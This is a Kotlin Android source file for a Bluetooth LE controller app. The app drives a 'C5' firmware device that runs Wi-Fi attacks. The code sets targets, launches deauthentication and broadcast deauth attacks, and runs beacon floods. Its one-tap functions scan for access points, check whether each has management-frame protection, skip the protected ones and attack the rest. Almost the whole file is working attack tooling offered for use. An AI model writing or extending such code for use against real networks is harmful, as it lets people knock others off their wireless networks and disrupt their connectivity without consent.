package com.c5.glass

import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothGatt
import android.bluetooth.BluetoothGattCallback
import android.bluetooth.BluetoothGattCharacteristic
import android.bluetooth.BluetoothGattDescriptor
import android.bluetooth.BluetoothGattService
import android.bluetooth.BluetoothManager
import android.bluetooth.BluetoothProfile
import android.bluetooth.le.ScanCallback
import android.bluetooth.le.ScanFilter
import android.bluetooth.le.ScanResult
import android.bluetooth.le.ScanSettings
import android.content.Context
import android.os.Build
import android.os.Handler
import android.os.Looper
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateListOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.setValue
import org.json.JSONObject
import java.nio.charset.StandardCharsets
import java.text.SimpleDateFormat
import java.util.ArrayDeque
import java.util.Date
import java.util.Locale
import java.util.UUID
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.Executors

data class Ap(val ssid: String, val mac: String, val ch: Int, val rssi: Int, val auth: String)
data class Sta(val mac: String, val bssid: String, val ssid: String, val ch: Int, val rssi: Int)
data class Bssid(val mac: String, val ch: Int, val ssid: String)
data class LogLine(val time: String, val msg: String, val level: Int)

/**
 * BLE transport + protocol v2 for the C5 console firmware.
 * All Compose state is written on the main thread.
 */
class BleController(context: Context) {

    companion object {
        val SVC: UUID = UUID.fromString("6e400001-b5a3-f393-e0a9-e50e24dcca9e")
        val RX: UUID = UUID.fromString("6e400002-b5a3-f393-e0a9-e50e24dcca9e")
        val TX: UUID = UUID.fromString("6e400003-b5a3-f393-e0a9-e50e24dcca9e")
        val CCCD: UUID = UUID.fromString("00002902-0000-1000-8000-00805f9b34fb")
    }

    private val app = context.applicationContext
    private val main = Handler(Looper.getMainLooper())
    private val io = Executors.newSingleThreadExecutor()
    private val fmt = SimpleDateFormat("HH:mm:ss", Locale.US)

    // ---- connection state ----
    var connected by mutableStateOf(false); private set
    var connText by mutableStateOf("未连接"); private set
    var scanning by mutableStateOf(false); private set

    // ---- telemetry ----
    var running by mutableStateOf(false); private set
    var mode by mutableStateOf("deauth"); private set
    var ch by mutableStateOf(1); private set
    var target by mutableStateOf(""); private set
    var targetSet by mutableStateOf(false); private set
    var runningTime by mutableStateOf(0L); private set
    var temp by mutableStateOf(Double.NaN); private set
    var heap by mutableStateOf(0L); private set
    var minHeap by mutableStateOf(0L); private set
    var apClients by mutableStateOf(-1); private set
    var txp by mutableStateOf(80); private set
    var guard by mutableStateOf(true); private set
    var bcast by mutableStateOf(false); private set
    var mix by mutableStateOf(true); private set
    var allSta by mutableStateOf(true); private set
    var watchOn by mutableStateOf(false); private set
    var watchText by mutableStateOf("未监控"); private set
    var apOn by mutableStateOf(false); private set
    var beaconOn by mutableStateOf(false); private set
    var beaconSsids by mutableStateOf(0); private set
    var beaconCh by mutableStateOf(0); private set
    var beaconTotal by mutableStateOf(0L); private set
    var detectOn by mutableStateOf(false); private set
    var detectTotal by mutableStateOf(0L); private set
    var detectRate by mutableStateOf(0L); private set
    var sent by mutableStateOf(0L); private set
    var fail by mutableStateOf(0L); private set
    var matched by mutableStateOf(0); private set
    var pps by mutableStateOf(0L); private set
    var ppsEma by mutableStateOf(0.0); private set
    var ppsPeak by mutableStateOf(0L); private set
    var ppsSum by mutableStateOf(0L); private set
    var ppsN by mutableStateOf(0); private set
    var sessionStart by mutableStateOf(0L); private set
    var sessionEnd by mutableStateOf(0L); private set
    var sessionBase by mutableStateOf(0L); private set
    var failBase by mutableStateOf(0L); private set
    var lastUpdate by mutableStateOf(0L); private set
    var ver by mutableStateOf("c5"); private set
    var busy by mutableStateOf<String?>(null); private set

    val aps = mutableStateListOf<Ap>()
    val stas = mutableStateListOf<Sta>()
    val bssids = mutableStateListOf<Bssid>()
    val logs = mutableStateListOf<LogLine>()

    private var lastSent = 0L
    private var lastT = 0L
    private var prevRunning = false
    private var detLastT = 0L
    private var detLastTotal = 0L

    // ---- gatt ----
    private var gatt: BluetoothGatt? = null
    private var rx: BluetoothGattCharacteristic? = null
    private var tx: BluetoothGattCharacteristic? = null
    private var subscribed = false
    private var gotData = false

    // ---- protocol ----
    private var nextId = 1
    private val replies = ConcurrentHashMap<Int, JSONObject>()
    private val pendingAps = ConcurrentHashMap<Int, MutableList<JSONObject>>()
    private val pendingStas = ConcurrentHashMap<Int, MutableList<JSONObject>>()
    private val rxBuf = ArrayDeque<Byte>()
    private val writeLock = Any()

    fun log(msg: String, level: Int = 0) {
        val line = LogLine(fmt.format(Date()), msg, level)
        main.post {
            logs.add(line)
            if (logs.size > 300) logs.removeAt(0)
        }
    }

    // ================================================================ scan/connect

    private val scanCb = object : ScanCallback() {
        override fun onScanResult(callbackType: Int, result: ScanResult) {
            val dev = result.device ?: return
            if (scanning) {
                scanning = false
                try {
                    adapter()?.bluetoothLeScanner?.stopScan(this)
                } catch (_: Throwable) {}
                connectGatt(dev)
            }
        }

        override fun onScanFailed(errorCode: Int) {
            main.post {
                scanning = false
                connText = "扫描失败($errorCode)"
            }
        }
    }

    private fun adapter(): BluetoothAdapter? =
        (app.getSystemService(Context.BLUETOOTH_SERVICE) as? BluetoothManager)?.adapter

    fun startConnect() {
        val a = adapter()
        if (a == null || !a.isEnabled) {
            main.post { connText = "蓝牙未开启" }
            return
        }
        scanning = true
        connText = "搜索设备…"
        val filters = listOf(
            ScanFilter.Builder().setServiceUuid(android.os.ParcelUuid(SVC)).build()
        )
        val settings = ScanSettings.Builder()
            .setScanMode(ScanSettings.SCAN_MODE_LOW_LATENCY)
            .build()
        try {
            a.bluetoothLeScanner?.startScan(filters, settings, scanCb)
        } catch (t: Throwable) {
            scanning = false
            connText = "无法开始扫描"
            log("扫描异常：${t.message}", 2)
        }
    }

    private fun connectGatt(dev: BluetoothDevice) {
        connText = "连接中…"
        gatt = if (Build.VERSION.SDK_INT >= 23) {
            dev.connectGatt(app, false, gattCb, BluetoothDevice.TRANSPORT_LE)
        } else {
            dev.connectGatt(app, false, gattCb)
        }
    }

    fun disconnect() {
        try {
            gatt?.disconnect()
            gatt?.close()
        } catch (_: Throwable) {}
        gatt = null
        subscribed = false
        gotData = false
        connected = false
        connText = "未连接"
    }

    fun close() {
        disconnect()
        io.shutdownNow()
    }

    private val gattCb = object : BluetoothGattCallback() {
        override fun onConnectionStateChange(g: BluetoothGatt, status: Int, newState: Int) {
            if (newState == BluetoothProfile.STATE_CONNECTED) {
                main.post { connText = "发现服务…" }
                g.discoverServices()
            } else if (newState == BluetoothProfile.STATE_DISCONNECTED) {
                main.post {
                    connected = false
                    subscribed = false
                    gotData = false
                    connText = "已断开"
                    bssids.clear()
                    aps.clear()
                    stas.clear()
                }
                log("连接断开", 2)
                try {
                    g.close()
                } catch (_: Throwable) {}
            }
        }

        override fun onServicesDiscovered(g: BluetoothGatt, status: Int) {
            if (status != BluetoothGatt.GATT_SUCCESS) return
            val svc: BluetoothGattService = g.getService(SVC) ?: run {
                main.post { connText = "服务未找到" }
                return
            }
            rx = svc.getCharacteristic(RX)
            tx = svc.getCharacteristic(TX)
            if (rx == null || tx == null) {
                main.post { connText = "特征缺失" }
                return
            }
            try {
                g.requestMtu(517)
                g.setCharacteristicNotification(tx, true)
                val d = tx!!.getDescriptor(CCCD)
                if (d == null) {
                    main.post { connText = "缺少通知描述符" }
                    return
                }
                val ok = if (Build.VERSION.SDK_INT >= 33) {
                    g.writeDescriptor(d, BluetoothGattDescriptor.ENABLE_NOTIFICATION_VALUE) ==
                        android.bluetooth.BluetoothStatusCodes.SUCCESS
                } else {
                    @Suppress("DEPRECATION")
                    d.value = BluetoothGattDescriptor.ENABLE_NOTIFICATION_VALUE
                    @Suppress("DEPRECATION")
                    g.writeDescriptor(d)
                }
                if (!ok) main.post { connText = "订阅请求失败" }
            } catch (t: Throwable) {
                main.post { connText = "订阅异常" }
            }
        }

        override fun onDescriptorWrite(
            g: BluetoothGatt,
            descriptor: BluetoothGattDescriptor,
            status: Int
        ) {
            if (descriptor.uuid != CCCD) return
            subscribed = status == BluetoothGatt.GATT_SUCCESS
            main.post {
                if (subscribed) {
                    connected = true
                    connText = "已连接"
                    log("通知已订阅")
                } else {
                    connText = "订阅失败($status)"
                    log("订阅失败 status=$status", 2)
                }
            }
        }

        override fun onMtuChanged(g: BluetoothGatt, mtu: Int, status: Int) {
            log("MTU=$mtu")
        }

        @Deprecated("Deprecated in API 33")
        override fun onCharacteristicChanged(
            g: BluetoothGatt,
            characteristic: BluetoothGattCharacteristic
        ) {
            if (Build.VERSION.SDK_INT < 33) {
                @Suppress("DEPRECATION")
                chunk(characteristic.value ?: return)
            }
        }

        override fun onCharacteristicChanged(
            g: BluetoothGatt,
            characteristic: BluetoothGattCharacteristic,
            value: ByteArray
        ) {
            chunk(value)
        }
    }

    // ================================================================ protocol

    private fun chunk(data: ByteArray) {
        val lines = ArrayList<String>()
        synchronized(rxBuf) {
            for (b in data) {
                if (b == '\n'.code.toByte()) {
                    if (rxBuf.isNotEmpty()) {
                        val arr = ByteArray(rxBuf.size)
                        var i = 0
                        while (rxBuf.isNotEmpty()) arr[i++] = rxBuf.removeFirst()
                        lines.add(String(arr, StandardCharsets.UTF_8).trim())
                    }
                } else {
                    rxBuf.addLast(b)
                    if (rxBuf.size > 8192) rxBuf.clear()
                }
            }
        }
        if (!gotData && lines.isNotEmpty()) {
            gotData = true
            log("已收到设备数据")
        }
        for (line in lines) {
            if (line.isEmpty()) continue
            val o = try {
                JSONObject(line)
            } catch (_: Throwable) {
                continue
            }
            val ev = o.optString("ev", "")
            when {
                ev == "st" -> onTelemetry(o)
                ev == "bs" -> {
                    val n = o.optInt("n", 0)
                    main.post {
                        bssids.clear()
                    }
                }
                ev == "b" -> {
                    val mac = o.optString("m")
                    val c = o.optInt("c")
                    val s = o.optString("s", "")
                    main.post {
                        val idx = bssids.indexOfFirst { it.mac.equals(mac, true) }
                        if (idx >= 0) bssids[idx] = Bssid(mac, c, if (s.isNotEmpty()) s else bssids[idx].ssid)
                        else bssids.add(Bssid(mac, c, s))
                    }
                }
                ev == "ap" -> {
                    val id = o.optInt("id", -1)
                    if (id >= 0) pendingAps.getOrPut(id) { ArrayList() }.add(o.optJSONObject("ap") ?: continue)
                }
                ev == "sta" -> {
                    val id = o.optInt("id", -1)
                    if (id >= 0) pendingStas.getOrPut(id) { ArrayList() }.add(o.optJSONObject("sta") ?: continue)
                }
                ev == "watch" -> {
                    val b = o.optString("bssid", "")
                    val c = o.optInt("ch", 0)
                    val r = o.optInt("rssi", 0)
                    main.post { watchText = "监控：$b  ch$c  ${r}dBm" }
                }
                ev == "deauth" -> {
                    val ct = o.optInt("ct", 0)
                    main.post {
                        detectTotal += ct
                        val now = System.currentTimeMillis()
                        if (detLastT == 0L) {
                            detLastT = now
                            detLastTotal = detectTotal
                        } else if (now - detLastT >= 800) {
                            detectRate = (detectTotal - detLastTotal) * 1000 / (now - detLastT)
                            detLastTotal = detectTotal
                            detLastT = now
                        }
                        log("deauth ${o.optString("src")} → ${o.optString("dst")} ×$ct")
                    }
                }
                ev == "warn" -> log(o.optString("msg", "告警"), 2)
                ev == "scan" -> log("扫描 ${o.optString("phase")}")
            }
            if (o.has("id")) {
                val id = o.optInt("id", -1)
                if (o.optInt("done", 0) == 1) {
                    val a = pendingAps.remove(id)
                    val s = pendingStas.remove(id)
                    if (a != null) {
                        val arr = org.json.JSONArray()
                        a.forEach { arr.put(it) }
                        o.put("aps", arr)
                    }
                    if (s != null) {
                        val arr = org.json.JSONArray()
                        s.forEach { arr.put(it) }
                        o.put("stas", arr)
                    }
                }
                replies[id] = o
            }
        }
    }

    private fun onTelemetry(o: JSONObject) {
        val now = System.currentTimeMillis()
        val sn = o.optLong("sn", 0)
        val run = o.optInt("run", 0) == 1
        main.post {
            running = run
            mode = o.optString("md", "deauth")
            ch = o.optInt("ch", 1)
            targetSet = o.optInt("ts", 0) == 1
            target = o.optString("tg", "")
            watchOn = o.optInt("wt", 0) == 1
            ver = o.optString("vr", "?")
            txp = o.optInt("tx", 80)
            guard = o.optInt("gd", 1) == 1
            bcast = o.optInt("bc", 0) == 1
            mix = o.optInt("mx", 1) == 1
            allSta = o.optInt("as", 1) == 1
            detectOn = o.optInt("dt", 0) == 1
            apOn = o.optInt("ap", 0) == 1
            beaconOn = o.optInt("bcn", 0) == 1
            beaconSsids = o.optInt("bcs", 0)
            beaconCh = o.optInt("bch", 0)
            beaconTotal = o.optLong("bct", 0)
            fail = o.optLong("fail", 0)
            matched = o.optInt("mat", 0)
            temp = o.optDouble("tp", Double.NaN)
            heap = o.optLong("hp", 0)
            minHeap = o.optLong("mh", 0)
            runningTime = o.optLong("up", 0)
            apClients = o.optInt("cl", -1)
            lastUpdate = now

            if (lastT > 0 && sn >= lastSent) {
                val dt = (now - lastT) / 1000.0
                if (dt > 0.4) {
                    pps = ((sn - lastSent) / dt).toLong()
                    ppsEma = if (ppsEma <= 0) pps.toDouble() else ppsEma * 0.6 + pps * 0.4
                }
            }
            lastSent = sn
            lastT = now
            sent = sn
            if (run && !prevRunning) {
                sessionStart = now
                sessionBase = sn
                failBase = fail
                ppsEma = 0.0
                ppsPeak = 0
                ppsSum = 0
                ppsN = 0
            }
            if (run) {
                if (pps > ppsPeak) ppsPeak = pps
                ppsSum += pps
                ppsN++
            }
            if (!run && prevRunning) sessionEnd = now
            prevRunning = run
        }
    }

    private fun write(cmd: String): Boolean {
        val g = gatt ?: return false
        val c = rx ?: return false
        val bytes = ("@$cmd\n").toByteArray(StandardCharsets.UTF_8)
        synchronized(writeLock) {
            repeat(3) {
                try {
                    val ok = if (Build.VERSION.SDK_INT >= 33) {
                        g.writeCharacteristic(
                            c, bytes, BluetoothGattCharacteristic.WRITE_TYPE_NO_RESPONSE
                        ) == android.bluetooth.BluetoothStatusCodes.SUCCESS
                    } else {
                        @Suppress("DEPRECATION")
                        c.writeType = BluetoothGattCharacteristic.WRITE_TYPE_NO_RESPONSE
                        @Suppress("DEPRECATION")
                        c.value = bytes
                        @Suppress("DEPRECATION")
                        g.writeCharacteristic(c)
                    }
                    if (ok) return true
                } catch (_: Throwable) {}
                try {
                    Thread.sleep(35)
                } catch (_: InterruptedException) {}
            }
        }
        return false
    }

    /** Blocking request; call from [runAsync] only. */
    private fun req(cmd: String, timeoutMs: Long): JSONObject {
        if (!connected) throw IllegalStateException("未连接")
        val id = synchronized(this) { nextId++ }
        if (!write("$id $cmd")) throw IllegalStateException("写入失败")
        val end = System.currentTimeMillis() + timeoutMs
        while (System.currentTimeMillis() < end) {
            replies[id]?.let { return it }
            try {
                Thread.sleep(25)
            } catch (_: InterruptedException) {}
        }
        throw IllegalStateException("超时")
    }

    fun runAsync(block: () -> Unit) {
        io.execute {
            try {
                block()
            } catch (t: Throwable) {
                log("操作失败：${t.message}", 2)
            }
        }
    }

    private fun fire(cmd: String, okMsg: String? = null) {
        runAsync {
            try {
                req(cmd, 8000)
                if (okMsg != null) log(okMsg)
            } catch (t: Throwable) {
                log("${cmd} 失败：${t.message}", 2)
            }
        }
    }

    // ================================================================ commands

    fun setTargetMac(mac: String) = fire("target $mac", "目标已设置")
    fun clearTarget() = fire("target clear", "目标已清除")
    fun addBssid(mac: String, ch: Int, ssid: String) =
        fire("bssid $mac $ch${if (ssid.isNotEmpty()) " $ssid" else ""}", "已加入 $mac")
    fun delBssid(i: Int) = fire("del $i", "已删除")
    fun clearBssids() = fire("clear", "已清空 BSSID")
    fun setAttackMode(m: String) = fire("mode $m", "模式：$m")
    fun setBroadcast(on: Boolean) = fire("bcast ${if (on) "on" else "off"}")
    fun setMixMode(on: Boolean) = fire("mix ${if (on) "on" else "off"}")
    fun setAllClients(on: Boolean) = fire("allsta ${if (on) "on" else "off"}")
    fun setGuardMode(on: Boolean) = fire("guard ${if (on) "on" else "off"}")
    fun setTxPower(v: Int) = fire("txp $v")
    fun setChannelCmd(v: Int) = fire("ch $v")
    fun start(sec: Int) = fire(if (sec > 0) "start $sec" else "start", "攻击已启动")
    fun stop() = fire("stop", "已停止")
    fun reboot() = fire("reboot")
    fun setHotspot(on: Boolean) = fire("ap ${if (on) "on" else "off"}")
    fun detect(on: Boolean) = fire("detect ${if (on) "on" else "off"}")
    fun watch(mac: String) = fire("watch $mac", "开始监控")
    fun stopWatch() = fire("watch stop", "已停止监控")
    fun findSta(mac: String) = fire("findsta $mac")
    fun rsn(mac: String, ch: Int, onResult: (String) -> Unit) {
        runAsync {
            try {
                val r = req("rsn $mac $ch", 15000)
                val txt = if (r.optBoolean("ok")) {
                    "PMF: mfpc=${r.optInt("mfpc")} mfpr=${r.optInt("mfpr")} akm=${r.optString("akm")}"
                } else "读取失败"
                log(txt)
                main.post { onResult(txt) }
            } catch (t: Throwable) {
                log("rsn 失败：${t.message}", 2)
            }
        }
    }

    fun scanAps(full: Boolean, onDone: (Int) -> Unit) {
        runAsync {
            updateBusy(if (full) "全信道扫描…" else "扫描中…")
            try {
                val r = req(if (full) "scan full" else "scan", if (full) 45000 else 22000)
                val arr = r.optJSONArray("aps") ?: org.json.JSONArray()
                val list = ArrayList<Ap>()
                for (i in 0 until arr.length()) {
                    val o = arr.getJSONObject(i)
                    list.add(
                        Ap(
                            o.optString("ssid", ""),
                            o.optString("mac", ""),
                            o.optInt("ch", 0),
                            o.optInt("rssi", -100),
                            o.optString("auth", "?")
                        )
                    )
                }
                main.post {
                    aps.clear()
                    aps.addAll(list)
                    onDone(list.size)
                }
                log("扫描完成：${list.size} 个 AP")
            } catch (t: Throwable) {
                log("扫描失败：${t.message}", 2)
                main.post { onDone(-1) }
            } finally {
                updateBusy(null)
            }
        }
    }

    fun scanStations(ch: Int, onDone: (Int) -> Unit) {
        runAsync {
            updateBusy("监听客户端…")
            try {
                val r = req(if (ch > 0) "stations $ch" else "stations", 30000)
                val arr = r.optJSONArray("stas") ?: org.json.JSONArray()
                val list = ArrayList<Sta>()
                for (i in 0 until arr.length()) {
                    val o = arr.getJSONObject(i)
                    list.add(
                        Sta(
                            o.optString("mac", ""),
                            o.optString("bssid", ""),
                            o.optString("s", ""),
                            o.optInt("ch", 0),
                            o.optInt("rssi", -100)
                        )
                    )
                }
                main.post {
                    stas.clear()
                    stas.addAll(list)
                    onDone(list.size)
                }
                log("客户端发现：${list.size} 个")
            } catch (t: Throwable) {
                log("发现失败：${t.message}", 2)
                main.post { onDone(-1) }
            } finally {
                updateBusy(null)
            }
        }
    }

    /** One tap: check PMF per BSSID, add the usable ones, then broadcast attack. */
    fun quickSsidAttack(list: List<Ap>, onDone: (Int, Int) -> Unit) {
        runAsync {
            updateBusy("检查 PMF…")
            var added = 0
            var pmf = 0
            try {
                for (a in list) {
                    var usable = true
                    try {
                        val r = req("rsn ${a.mac} ${a.ch}", 15000)
                        if (r.optBoolean("ok") &&
                            (r.optInt("mfpc", 0) == 1 || r.optInt("mfpr", 0) == 1)
                        ) {
                            usable = false
                            pmf++
                        }
                    } catch (_: Throwable) {
                    }
                    if (usable) {
                        try {
                            req("bssid ${a.mac} ${a.ch}${if (a.ssid.isNotEmpty()) " ${a.ssid}" else ""}", 8000)
                            added++
                        } catch (_: Throwable) {
                        }
                    }
                }
                if (added > 0) {
                    req("bcast on", 4000)
                    req("start", 8000)
                    log("一键攻击：$added 个 BSSID${if (pmf > 0) "（跳过 $pmf 个 PMF）" else ""}")
                } else {
                    log("该 SSID 全部开启 PMF，deauth 无效", 1)
                }
            } catch (t: Throwable) {
                log("一键攻击失败：${t.message}", 2)
            } finally {
                updateBusy(null)
                main.post { onDone(added, pmf) }
            }
        }
    }

    fun beaconStart(ch: Int, auto: Int, list: String) {
        val cmd = if (list.isNotBlank()) "beacon start $ch $list"
        else "beacon start $ch auto ${auto.coerceAtLeast(1)}"
        fire(cmd, "泛洪已启动")
    }

    fun beaconStop() = fire("beacon stop", "泛洪已停止")

    fun ping() = fire("ping", "状态已刷新")

    /** One tap: add this AP, switch to broadcast and start attacking it. */
    fun broadcastAttackAp(mac: String, ch: Int, ssid: String) {
        runAsync {
            updateBusy("准备广播攻击 $mac…")
            try {
                req("bssid $mac $ch${if (ssid.isNotEmpty()) " $ssid" else ""}", 8000)
                req("bcast on", 4000)
                req("start", 8000)
                log("广播攻击 $mac")
            } catch (t: Throwable) {
                log("广播攻击失败：${t.message}", 2)
            } finally {
                updateBusy(null)
            }
        }
    }

    /** Phone-scan result: confirm the AP with the device, then add it. */
    fun verifyAdd(mac: String, ch: Int, ssid: String, onDone: (Boolean) -> Unit) {
        runAsync {
            updateBusy("设备校验 $mac…")
            try {
                val v = req("verify $mac $ch", 25000)
                if (!v.optBoolean("ok") || v.optInt("found", 0) != 1) {
                    log("设备没扫到 $mac（可能太远）", 1)
                    main.post { onDone(false) }
                    return@runAsync
                }
                req("bssid $mac $ch${if (ssid.isNotEmpty()) " $ssid" else ""}", 8000)
                log("已验证并加入 $mac")
                main.post { onDone(true) }
            } catch (t: Throwable) {
                log("校验失败：${t.message}", 2)
                main.post { onDone(false) }
            } finally {
                updateBusy(null)
            }
        }
    }

    /** Add every BSSID of one SSID, optionally switch to broadcast and start. */
    fun addGroup(list: List<Ap>, attack: Boolean, onDone: (Int) -> Unit) {
        runAsync {
            updateBusy(if (attack) "准备一键攻击…" else "加入 ${list.size} 个 BSSID…")
            var ok = 0
            try {
                for (a in list) {
                    try {
                        req("bssid ${a.mac} ${a.ch}${if (a.ssid.isNotEmpty()) " ${a.ssid}" else ""}", 8000)
                        ok++
                    } catch (_: Throwable) {
                    }
                }
                if (attack && ok > 0) {
                    req("bcast on", 4000)
                    req("start", 8000)
                    log("已对 ${a2s(list)} 启动广播攻击")
                } else {
                    log("已加入 $ok 个 BSSID")
                }
            } catch (t: Throwable) {
                log("操作失败：${t.message}", 2)
            } finally {
                updateBusy(null)
                main.post { onDone(ok) }
            }
        }
    }

    private fun a2s(list: List<Ap>): String = list.firstOrNull()?.ssid?.ifEmpty { "该 SSID" } ?: "该 SSID"

    private fun updateBusy(v: String?) {
        main.post { busy = v }
    }

    /** Export scan results to Download/c5-export-*.csv. */
    fun exportCsv(ctx: Context, onDone: (String) -> Unit) {
        runAsync {
            try {
                val sb = StringBuilder("type,ssid,mac,channel,rssi,auth\n")
                for (a in aps) {
                    sb.append("ap,\"").append(a.ssid.replace("\"", "\"\"")).append("\",")
                        .append(a.mac).append(',').append(a.ch).append(',')
                        .append(a.rssi).append(',').append(a.auth).append('\n')
                }
                for (s in stas) {
                    sb.append("client,\"").append(s.ssid.replace("\"", "\"\"")).append("\",")
                        .append(s.mac).append(',').append(s.ch).append(',')
                        .append(s.rssi).append(",-\n")
                }
                val name = "c5-export-${System.currentTimeMillis()}.csv"
                val path = if (Build.VERSION.SDK_INT >= 29) {
                    val values = android.content.ContentValues().apply {
                        put(android.provider.MediaStore.MediaColumns.DISPLAY_NAME, name)
                        put(android.provider.MediaStore.MediaColumns.MIME_TYPE, "text/csv")
                        put(android.provider.MediaStore.MediaColumns.RELATIVE_PATH,
                            android.os.Environment.DIRECTORY_DOWNLOADS)
                    }
                    val uri = ctx.contentResolver.insert(
                        android.provider.MediaStore.Downloads.EXTERNAL_CONTENT_URI, values
                    ) ?: throw IllegalStateException("无法创建文件")
                    ctx.contentResolver.openOutputStream(uri)?.use {
                        it.write(sb.toString().toByteArray(Charsets.UTF_8))
                    }
                    "Download/$name"
                } else {
                    val f = java.io.File(ctx.getExternalFilesDir(null), name)
                    f.writeText(sb.toString())
                    f.absolutePath
                }
                log("已导出：$path")
                main.post { onDone(path) }
            } catch (t: Throwable) {
                log("导出失败：${t.message}", 2)
                main.post { onDone("") }
            }
        }
    }
}
